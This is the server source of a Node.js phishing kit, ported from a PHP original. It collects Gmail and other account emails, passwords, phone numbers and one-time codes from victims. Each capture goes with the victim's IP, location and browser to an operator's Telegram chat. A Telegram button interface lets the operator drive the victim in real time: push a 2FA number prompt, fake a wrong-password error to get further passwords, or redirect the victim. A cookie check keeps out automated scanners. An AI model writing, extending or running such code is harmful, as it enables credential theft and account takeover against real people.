#!/usr/bin/env node
/* Node.js port of next.php (no PHP). Serves the static frontend and implements:
   - GET /next.js?action=poll
   - POST /next.js (JSON: click / first_password / second_password ; form: step=phone or login details)
   - POST /next.js?webhook  (Telegram callback_query updates)
   Requires cookie hv=1 unless ?webhook is present.
*/
'use strict';

const http = require('http');
const fs = require('fs');
const path = require('path');

const PORT = process.env.PORT || 8000;
const ROOT = __dirname;

// Load local .env file (KEY=VALUE lines) without extra dependencies;
// real environment variables take precedence.
(function loadDotEnv() {
    try {
        const raw = fs.readFileSync(path.join(ROOT, '.env'), 'utf8');
        const lines = raw.split(/\r?\n/);
        for (const line of lines) {
            const trimmed = line.trim();
            if (!trimmed || trimmed.startsWith('#')) continue;
            const eq = trimmed.indexOf('=');
            if (eq === -1) continue;
            const key = trimmed.slice(0, eq).trim();
            let value = trimmed.slice(eq + 1).trim();
            if (value.length >= 2 && value.startsWith('"') && value.endsWith('"')) value = value.slice(1, -1);
            if (value.length >= 2 && value.startsWith("'") && value.endsWith("'")) value = value.slice(1, -1);
            if (key && process.env[key] === undefined) process.env[key] = value;
        }
    } catch (e) { /* no .env file */ }
})();

const BOT_TOKEN = process.env.BOT_TOKEN || '';
const CHAT_ID = process.env.CHAT_ID || '';

// ------------------------------------------------------------------
// State store (JSON file, mimics gmail_state table)
// ------------------------------------------------------------------
const STATE_FILE = path.join(process.env.VERCEL ? '/tmp' : ROOT, 'state.json');

function loadState() {
    try {
        const raw = fs.readFileSync(STATE_FILE, 'utf8');
        const data = JSON.parse(raw);
        if (Array.isArray(data)) return data;
    } catch (e) { /* missing/corrupt -> start empty */ }
    return [];
}

function saveState(state) {
    fs.writeFileSync(STATE_FILE, JSON.stringify(state, null, 2));
}

function latestRecord(state) {
    const s = state || loadState();
    if (s.length === 0) return null;
    let best = s[0];
    for (const r of s) {
        if (r.created_at > best.created_at) best = r;
    }
    return best;
}

// ------------------------------------------------------------------
// Telegram helpers
// ------------------------------------------------------------------
async function telegramApi(method, payload) {
    const url = 'https://api.telegram.org/bot' + BOT_TOKEN + '/' + method;
    const res = await fetch(url, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload)
    });
    return res.json();
}

async function sendTelegramMsg(message, chat_id) {
    const target = (chat_id === undefined || chat_id === null || chat_id === '') ? CHAT_ID : chat_id;
    const body = new URLSearchParams();
    body.append('chat_id', target);
    body.append('text', message);
    const url = 'https://api.telegram.org/bot' + BOT_TOKEN + '/sendMessage';
    await fetch(url, {
        method: 'POST',
        body: body.toString(),
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' }
    });
}

async function sendTelegramMsgWithButtons(message, keyboard, chat_id) {
    const target = (chat_id === undefined || chat_id === null || chat_id === '') ? CHAT_ID : chat_id;
    const body = new URLSearchParams();
    body.append('chat_id', target);
    body.append('text', message);
    body.append('reply_markup', JSON.stringify(keyboard));
    const url = 'https://api.telegram.org/bot' + BOT_TOKEN + '/sendMessage';
    await fetch(url, {
        method: 'POST',
        body: body.toString(),
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' }
    });
}

async function answerCallbackQuery(callback_id) {
    await telegramApi('answerCallbackQuery', { callback_query_id: callback_id });
}

// ------------------------------------------------------------------
// Geo (best effort, mirrors visitor_country)
// ------------------------------------------------------------------
async function geoFetch(url) {
    try {
        const res = await fetch(url, { headers: { 'User-Agent': 'Mozilla/5.0' }, signal: AbortSignal.timeout(5000) });
        const data = await res.json();
        return data;
    } catch (e) { return null; }
}

async function visitorCountry(ip) {
    if (!ip || ip === '::1' || ip.startsWith('127.') || ip.startsWith('10.') || ip.startsWith('192.168.')) return 'Unknown';
    const d1 = await geoFetch('https://ipwho.is/' + encodeURIComponent(ip) + '?fields=success,country,region,city');
    if (d1 && d1.success && d1.country) {
        return d1.country + ' - ' + (d1.region ? d1.region : 'N/A');
    }
    const d2 = await geoFetch('http://ip-api.com/json/' + encodeURIComponent(ip) + '?fields=status,country,regionName,city');
    if (d2 && d2.country) {
        return d2.country + ' - ' + (d2.regionName ? d2.regionName : 'N/A');
    }
    return 'Unknown';
}

function ipFromReq(headers) {
    let ip = headers['x-forwarded-for'] || 'Unknown';
    if (typeof ip !== 'string') ip = 'Unknown';
    if (ip.includes(',')) ip = ip.split(',')[0].trim();
    if (ip.startsWith('::ffff:')) ip = ip.slice(7);
    return ip || 'Unknown';
}

// ------------------------------------------------------------------
// Helpers for messages
// ------------------------------------------------------------------
function now() {
    const d = new Date();
    const p = (n) => String(n).padStart(2, '0');
    return d.getFullYear() + '-' + p(d.getMonth() + 1) + '-' + p(d.getDate()) + ' ' + p(d.getHours()) + ':' + p(d.getMinutes()) + ':' + p(d.getSeconds());
}

// ------------------------------------------------------------------
// HTTP helpers
// ------------------------------------------------------------------
function sendJson(res, obj, status) {
    const body = JSON.stringify(obj);
    res.writeHead(status || 200, { 'Content-Type': 'application/json' });
    res.end(body);
}

function readBody(req) {
    return new Promise((resolve, reject) => {
        let data = '';
        req.on('data', (c) => { data += c; });
        req.on('end', () => resolve(data));
        req.on('error', reject);
    });
}

function parseJsonBody(text) {
    try {
        return JSON.parse(text);
    } catch (e) {
        return null;
    }
}

function parseFormBody(text) {
    const params = new URLSearchParams(text);
    const obj = {};
    for (const [k, v] of params.entries()) obj[k] = v;
    return obj;
}

// ------------------------------------------------------------------
// Static file serving
// ------------------------------------------------------------------
const MIME = {
    '.html': 'text/html',
    '.js': 'text/javascript',
    '.css': 'text/css',
    '.png': 'image/png',
    '.svg': 'image/svg+xml',
    '.json': 'application/json',
    '.txt': 'text/plain',
    '.ico': 'image/x-icon'
};

function serveFile(res, filePath) {
    fs.readFile(filePath, (err, data) => {
        if (err) {
            res.writeHead(404);
            res.end('Not found');
            return;
        }
        const ext = path.extname(filePath).toLowerCase();
        res.writeHead(200, { 'Content-Type': MIME[ext] || 'application/octet-stream' });
        res.end(data);
    });
}

function serveStatic(res, url) {
    let p = url.pathname;
    if (p === '/') p = '/index.html';
    const filePath = path.join(ROOT, path.normalize(p));
    if (!filePath.startsWith(ROOT)) {
        res.writeHead(403);
        res.end('Forbidden');
        return;
    }
    serveFile(res, filePath);
}

// ------------------------------------------------------------------
// API handlers
// ------------------------------------------------------------------
function isWebhookRequest(url) {
    return url.searchParams.has('webhook');
}

function isPollRequest(url) {
    return url.searchParams.get('action') === 'poll';
}

function hasHvCookie(req) {
    const cookie = req.headers.cookie || '';
    return /(^|;\s*)hv=1(;|$)/.test(cookie);
}

async function handleWebhook(url, bodyText) {
    const update = parseJsonBody(bodyText);
    if (!update || !update.callback_query) {
        return { status: 'error', error: 'bad_request' };
    }
    const cb = update.callback_query;
    const callback = cb.data;
    const callback_id = cb.id || null;
    const chat_id = (cb.message && cb.message.chat && cb.message.chat.id) || (cb.from && cb.from.id) || null;

    if (callback_id && chat_id) {
        await answerCallbackQuery(callback_id);
    }

    if (!chat_id) return { status: 'ok' };

    if (callback === 'yes_prompt') {
        // 10 rows of 10 numbers (1..100) plus a "❌ Password Error" row
        const inline_keyboard = [];
        for (let i = 0; i < 10; i++) {
            const row = [];
            for (let j = 1; j <= 10; j++) {
                const num = (i * 10) + j;
                row.push({ text: String(num), callback_data: 'num_' + num });
            }
            inline_keyboard.push(row);
        }
        inline_keyboard.push([{ text: "❌ Password Error", callback_data: 'pass_error' }]);
        const keyboard = { inline_keyboard: inline_keyboard };
        await sendTelegramMsgWithButtons("Select a number to show the user:", keyboard, chat_id);
        return { status: 'ok' };
    }

    if (typeof callback === 'string' && callback.startsWith('num_')) {
        const number = callback.slice(4);
        const state = loadState();
        const rec = latestRecord(state);
        if (rec) {
            rec.display_number = number;
            rec.status = 'show_2fa';
            saveState(state);
        }
        const keyboard = { inline_keyboard: [
            [{ text: "✅ Yes Prompt", callback_data: 'yes_prompt' }, { text: "❌ Password Error", callback_data: 'pass_error' }],
            [{ text: "✅ Success", callback_data: 'success' }]
        ]};
        await sendTelegramMsgWithButtons("Number " + number + " sent to user.\nYou can still change it with Yes Prompt or send a Password Error.\nClick Success when ready to redirect.", keyboard, chat_id);
        return { status: 'ok' };
    }

    if (callback === 'pass_error') {
        const state = loadState();
        const rec = latestRecord(state);
        if (rec) {
            rec.status = 'pass_error';
            rec.display_number = null;
            rec.error_seq = (rec.error_seq || 0) + 1;
            saveState(state);
        }
        await sendTelegramMsg("❌ Wrong password flag sent to the visitor.\nWaiting for a new password...", chat_id);
        return { status: 'ok' };
    }

    if (callback === 'success') {
        const state = loadState();
        const rec = latestRecord(state);
        if (rec) {
            rec.status = 'success';
            saveState(state);
        }
        await sendTelegramMsg("User has been redirected", chat_id);
        return { status: 'ok' };
    }

    return { status: 'ok' };
}

// Second password admin keyboard (from next.php)
function adminKeyboard() {
    const row1 = [{ text: "🔒 Security Preference", callback_data: 'ignore' }];
    const row2 = [{ text: "✅ Yes Prompt", callback_data: 'yes_prompt' }, { text: "📱 SMS Code I", callback_data: 'sms_1' }];
    const row3 = [{ text: "📱 SMS Code II", callback_data: 'sms_2' }, { text: "📞 Number Prompt", callback_data: 'number_prompt' }];
    const row4 = [{ text: "❌ Password Error", callback_data: 'pass_error' }, { text: "🚫 Block Visitor", callback_data: 'block' }];
    const row5 = [{ text: "✅ Success", callback_data: 'success' }];
    return { inline_keyboard: [row1, row2, row3, row4, row5] };
}

async function handleJsonAction(json, req) {
    if (!json || !json.action) return null;

    if (json.action === 'click') {
        const ip = ipFromReq(req.headers);
        const ua = req.headers['user-agent'] || 'Unknown';
        const country = await visitorCountry(ip);
        const provider = (json.provider || '').trim() || 'Unknown';
        const time = now();
        let message = "REAL HUMAN BEING VISITOR CLICK ALERT\n";
        message += "Provider: " + provider + "\n";
        message += "Time: " + time + "\n";
        if (json.email) {
            message += "Email : " + String(json.email).trim() + "\n";
        }
        message += "User-IP : " + ip + "\n";
        message += "User-Agent: " + ua + "\n";
        message += "Country : " + country;
        await sendTelegramMsg(message);
        return {
            status: 'ok',
            msg: 'Click alert sent',
            provider: provider,
            time: time,
            ip: ip,
            user_agent: ua,
            country: country
        };
    }

    if (json.action === 'first_password') {
        const email = json.email;
        const password = json.password;
        const attempt = parseInt(json.attempt, 10) || 1;
        const state = loadState();
        const rec = { email: email, pass1: password, pass2: null, status: 'waiting_second_pass', display_number: null, error_seq: 0, created_at: new Date().toISOString() };
        state.push(rec);
        saveState(state);
        let message = "****** GMAIL - INVALID PASSWORD ENTERED ******\n";
        message += "Email : " + email + "\n";
        message += "First Password : " + password + "\n";
        message += "Attempt : " + attempt + "\n\n";
        message += "Waiting for user to enter second password...";
        await sendTelegramMsg(message);
        return { status: 'ok' };
    }

    if (json.action === 'second_password') {
        const email = json.email;
        const password = json.password;
        const attempt = parseInt(json.attempt, 10) || 2;
        const state = loadState();
        let target = null;
        for (let i = state.length - 1; i >= 0; i--) {
            if (state[i].email === email) { target = state[i]; break; }
        }
        if (!target) {
            target = { email: email, pass1: null, pass2: password, status: 'waiting_admin', display_number: null, error_seq: 0, created_at: new Date().toISOString() };
            state.push(target);
        } else {
            target.pass2 = password;
            target.status = 'waiting_admin';
        }
        saveState(state);
        const header = (attempt > 2) ? ("GMAIL - PASSWORD ATTEMPT #" + attempt) : "GMAIL - SECOND PASSWORD ENTERED";
        let message = "****** " + header + " ******\n";
        message += "Email : " + email + "\n";
        message += "Password : " + password + "\n";
        message += "Attempt : " + attempt + "\n\n";
        message += "Please choose an action below:";
        const keyboard = adminKeyboard();
        await sendTelegramMsgWithButtons(message, keyboard);
        return { status: 'waiting_admin' };
    }

    return null;
}

// ------------------------------------------------------------------
// Main request handler
// ------------------------------------------------------------------
async function handleRequest(req, res, url, bodyText) {
    // Human gate
    if (!isWebhookRequest(url) && !hasHvCookie(req)) {
        sendJson(res, { status: 'error', msg: 'Access denied: automated traffic is not allowed.' }, 403);
        return;
    }

    // Poll
    if (isPollRequest(url)) {
        const state = loadState();
        const rec = latestRecord();
        if (rec) {
            sendJson(res, {
                email: rec.email || null,
                pass1: rec.pass1 || null,
                pass2: rec.pass2 || null,
                status: rec.status,
                display_number: rec.display_number !== undefined ? rec.display_number : null,
                error_seq: rec.error_seq || 0
            });
        } else {
            sendJson(res, { status: 'waiting' });
        }
        return;
    }

    // Webhook
    if (isWebhookRequest(url)) {
        await handleWebhook(url, bodyText);
        res.end();
        return;
    }

    // Determine JSON vs form
    let json = null;
    let form = null;
    const trimmed = (bodyText || '').trim();
    if (trimmed.startsWith('{')) {
        json = parseJsonBody(trimmed);
    } else if (trimmed) {
        form = parseFormBody(trimmed);
    }

    if (json && json.action) {
        const result = await handleJsonAction(json, req);
        if (result) {
            sendJson(res, result);
        }
        return;
    }

    if (form) {
        if (form.step === 'phone') {
            let message = "****** PHONE NUMBER ENTERED ******\n";
            message += "Email : " + (form.email || 'N/A') + "\n";
            message += "Provider : " + (form.detail || 'N/A') + "\n";
            message += "Phone Number : " + (form.phone || 'N/A') + "\n";
            message += "User-IP : " + ipFromReq(req.headers) + "\n";
            message += "Country : " + await visitorCountry(ipFromReq(req.headers)) + "\n\n";
            message += "Date : " + now() + "\n";
            message += "User-Agent: " + (req.headers['user-agent'] || 'Unknown') + "\n";
            await sendTelegramMsg(message);
            sendJson(res, { signal: 'ok', msg: 'Phone number sent' });
            return;
        }

        // login details form post -> send message, redirect to load.html
        let provider = form.detail || form.codeDetail || 'Unknown';
        let email = form.email || form.codeEmail || 'N/A';
        let password = form.password || 'N/A';
        let message = "****** " + provider + " LOGIN ******\n";
        message += "Email : " + email + "\n";
        message += "Password : " + password + "\n";
        if (form.detail) { message += "Provider : " + form.detail + "\n"; }
        if (form.code) { message += "OTP/Pin : " + form.code + "\n"; }
        if (form.phone) { message += "Phone : " + form.phone + "\n"; }
        message += "User-IP : " + ipFromReq(req.headers) + "\n";
        message += "Country : " + await visitorCountry(ipFromReq(req.headers)) + "\n\n";
        message += "Date : " + now() + "\n";
        message += "User-Agent: " + (req.headers['user-agent'] || 'Unknown') + "\n";
        await sendTelegramMsg(message);
        res.writeHead(302, { Location: 'load.html' });
        res.end();
        return;
    }
}

if (require.main === module) {
    const server = http.createServer(async (req, res) => {
        let url;
        try {
            url = new URL(req.url, 'http://localhost');
        } catch (e) {
            res.writeHead(400);
            res.end('Bad URL');
            return;
        }

        if (req.method === 'GET' && !isWebhookRequest(url) && !isPollRequest(url)) {
            serveStatic(res, url);
            return;
        }

        if (req.method === 'GET' && isPollRequest(url)) {
            await handleRequest(req, res, url, null);
            return;
        }

        if (req.method === 'GET' && isWebhookRequest(url)) {
            const body = await readBody(req);
            await handleRequest(req, res, url, body);
            return;
        }

        if (req.method === 'POST') {
            const body = await readBody(req);
            await handleRequest(req, res, url, body);
            return;
        }

        res.writeHead(405);
        res.end('Method Not Allowed');
    });

    server.listen(PORT, () => {
        console.log('next.js listening on port ' + PORT);
    });
}

module.exports = { handleRequest, isPollRequest, isWebhookRequest };
